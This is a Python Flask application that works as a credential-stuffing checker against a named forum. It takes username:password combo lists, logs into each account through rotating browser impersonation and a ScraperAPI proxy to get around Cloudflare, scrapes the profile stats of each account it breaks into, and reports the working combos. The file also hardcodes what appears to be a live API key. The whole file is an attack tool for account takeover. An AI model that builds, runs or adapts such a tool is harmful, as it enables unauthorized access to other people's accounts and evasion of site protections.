import os, re, time, json, random, threading
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
from curl_cffi import requests as creq
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

BASE_URL = "https://nsfwph.org"
DELAY = float(os.environ.get("DELAY", "3"))
TIMEOUT = 65  # Increased for ScraperAPI Cloudflare solving

# YOUR SCRAPERAPI KEY
SCRAPER_API_KEY = "37f1c95394a46fcde742aba880448dcb"

IMPERSONATIONS = ["chrome124", "chrome123", "chrome120", "chrome110", "safari17_0", "edge101"]

def new_session():
    s = creq.Session(impersonate=random.choice(IMPERSONATIONS))
    
    if SCRAPER_API_KEY:
        # MUST use port 8000 for HTTPS
        proxy_url = f"http://scraperapi:{SCRAPER_API_KEY}@proxy-server.scraperapi.com:8000"
        s.proxies = {"http": proxy_url, "https": proxy_url}
        
    s.headers.update({
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Upgrade-Insecure-Requests": "1",
    })
    return s

def get_page(session, url):
    try:
        r = session.get(url, timeout=TIMEOUT, allow_redirects=True)
        return r
    except Exception as e:
        # This will print to your Render logs so you can see the exact error
        print(f"[!] REQUEST FAILED: {url} -> {e}")
        return None

def looks_like_login(response):
    if response is None: return True
    if "/login" in response.url.lower(): return True
    low = response.text.lower()
    return "logout" not in low and 'type="password"' in low

def get_login_form(response):
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form", id="pageLogin")
    if form is None:
        for cand in soup.find_all("form"):
            if cand.find("input", attrs={"name": "login"}) and cand.find("input", attrs={"name": "password"}):
                form = cand
                break
    return form

def login_account(session, username, password):
    response = get_page(session, urljoin(BASE_URL, "/login/"))
    
    if response is None:
        return False, "CONNECTION BLOCKED (Check Render Logs)"

    form = get_login_form(response)
    if form is None:
        return False, "FORM NOT FOUND (Blocked by Cloudflare or API Limit)"

    submit_url = urljoin(response.url, form.get("action", "/login/login"))
    data = {}
    for inp in form.find_all("input"):
        name = inp.get("name")
        if not name: continue
        if inp.get("type", "text").lower() in ("hidden", "submit"):
            data[name] = inp.get("value", "")
            
    data.update({"login": username, "password": password, "remember": "1"})
    data.setdefault("cookie_check", "1")
    data.setdefault("redirect", "/account/")

    try:
        r = session.post(submit_url, data=data, timeout=TIMEOUT, allow_redirects=True,
                         headers={"Referer": response.url, "Origin": BASE_URL, "Content-Type": "application/x-www-form-urlencoded"})
    except Exception as e:
        print(f"[!] POST FAILED: {e}")
        return False, f"LOGIN REQUEST ERROR: {e}"

    acc = get_page(session, BASE_URL + "/account/")
    if acc is None:
        return False, "CONNECTION BLOCKED ON ACCOUNT PAGE"

    if looks_like_login(acc) or "logout" not in acc.text.lower():
        return False, "LOGIN FAILED (wrong password)"
    
    return True, "LOGIN SUCCESSFUL"

def find_profile_url(session, username):
    response = get_page(session, BASE_URL + "/account/")
    if response is None or looks_like_login(response): return None
    soup = BeautifulSoup(response.text, "html.parser")
    username_lower = username.strip().lower()

    for a in soup.find_all("a", href=True):
        text = a.get_text(" ", strip=True)
        href = a.get("href", "")
        if text.lower() == username_lower and "/members/" in href:
            return urljoin(BASE_URL, href)

    for a in soup.find_all("a", href=True):
        href = a.get("href", "")
        if "/members/" not in href: continue
        full_url = urljoin(BASE_URL, href)
        parsed = urlparse(full_url)
        if parsed.netloc == "nsfwph.org" or parsed.netloc.endswith(".nsfwph.org"):
            return full_url
    return None

def extract_points(html):
    if not html: return None
    soup = BeautifulSoup(html, "html.parser")
    for element in soup.find_all(string=re.compile(r"^\s*Points\s*$", re.I)):
        parent = element.parent
        if parent:
            text = parent.get_text(" ", strip=True)
            match = re.search(r"Points\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
            if match: return match.group(1)
    for tag in soup.find_all(["li", "div", "dl", "dt", "dd", "aside", "span"]):
        text = tag.get_text(" ", strip=True)
        if not text or len(text) > 500: continue
        match = re.search(r"\bPoints\b\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
        if match: return match.group(1)
    return None

def extract_labeled_value(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).strip().lower()
        for wanted in labels:
            if label == wanted.lower():
                dd = dt.find_next_sibling("dd")
                if dd:
                    value = dd.get_text(" ", strip=True)
                    if value: return value
    return None

def extract_number_by_label(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).lower()
        if not any(label == wanted.lower() or wanted.lower() in label for wanted in labels): continue
        dd = dt.find_next_sibling("dd")
        if dd:
            value = dd.get_text(" ", strip=True)
            match = re.search(r"[\d,]+(?:\.\d+)?", value)
            if match: return match.group(0)
    return None

def extract_forum_level(soup, username):
    selectors = [".memberHeader-blurb", ".memberTooltip-blurb", ".userTitle"]
    for selector in selectors:
        for element in soup.select(selector):
            value = element.get_text(" ", strip=True)
            if not value or value.lower() == username.lower() or len(value) > 100: continue
            return value
    return None

def extract_profile_stats(html, username):
    if not html: return {"forum_level": None, "joined": None, "posts": None, "points": None}
    soup = BeautifulSoup(html, "html.parser")
    forum_level = extract_forum_level(soup, username)
    joined = extract_labeled_value(soup, ["Joined"])
    posts = extract_number_by_label(soup, ["Posts", "Messages"])
    points = extract_points(html)
    return {"forum_level": forum_level, "joined": joined, "posts": posts, "points": points}

def check_authenticated_pages(session, username):
    profile_url = find_profile_url(session, username)
    if not profile_url: return (None, "PROFILE NOT FOUND")
    
    response = get_page(session, profile_url)
    if response is None: return (None, "PROFILE REQUEST ERROR")
    
    profile_stats = extract_profile_stats(response.text, username)
    found_any = any(value is not None for value in profile_stats.values())
    if not found_any: return (None, "PROFILE DATA NOT FOUND")
    return (profile_stats, profile_url)

def check_account(username, password):
    session = new_session()
    try:
        logged_in, status = login_account(session, username, password)
        if not logged_in: return (None, status)
        
        profile_data, source = check_authenticated_pages(session, username)
        if profile_data is None: return (None, source)
        return (profile_data, None)
    except Exception as e:
        return (None, f"ERROR: {e}")

# ============================================================
# ROUTES
# ============================================================
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/check', methods=['POST'])
def api_check():
    data = request.json
    raw_accounts = data.get('accounts', '')
    accounts = []
    
    for line in raw_accounts.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line: continue
        username, password = line.split(":", 1)
        username, password = username.strip(), password.strip()
        if username: accounts.append((username, password))
    
    if not accounts:
        return jsonify({"error": "No valid accounts found"}), 400

    def generate():
        for index, (username, password) in enumerate(accounts, 1):
            yield json.dumps({"type": "log", "message": f"[{index}/{len(accounts)}] Targeting: {username}", "level": "warning"}) + "\n"
            
            profile_data, error = check_account(username, password)
            
            if profile_data:
                yield json.dumps({
                    "type": "result",
                    "username": username,
                    "combo": f"{username}:{password}",
                    "forum_level": profile_data.get('forum_level', 'N/A'),
                    "points": profile_data.get('points', '0'),
                    "joined": profile_data.get('joined', 'N/A'),
                    "posts": profile_data.get('posts', '0')
                }) + "\n"
            else:
                yield json.dumps({"type": "error", "username": username, "message": error}) + "\n"
            
            if index < len(accounts):
                time.sleep(DELAY)
                
        yield json.dumps({"type": "done"}) + "\n"

    return app.response_class(generate(), mimetype='application/json')

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
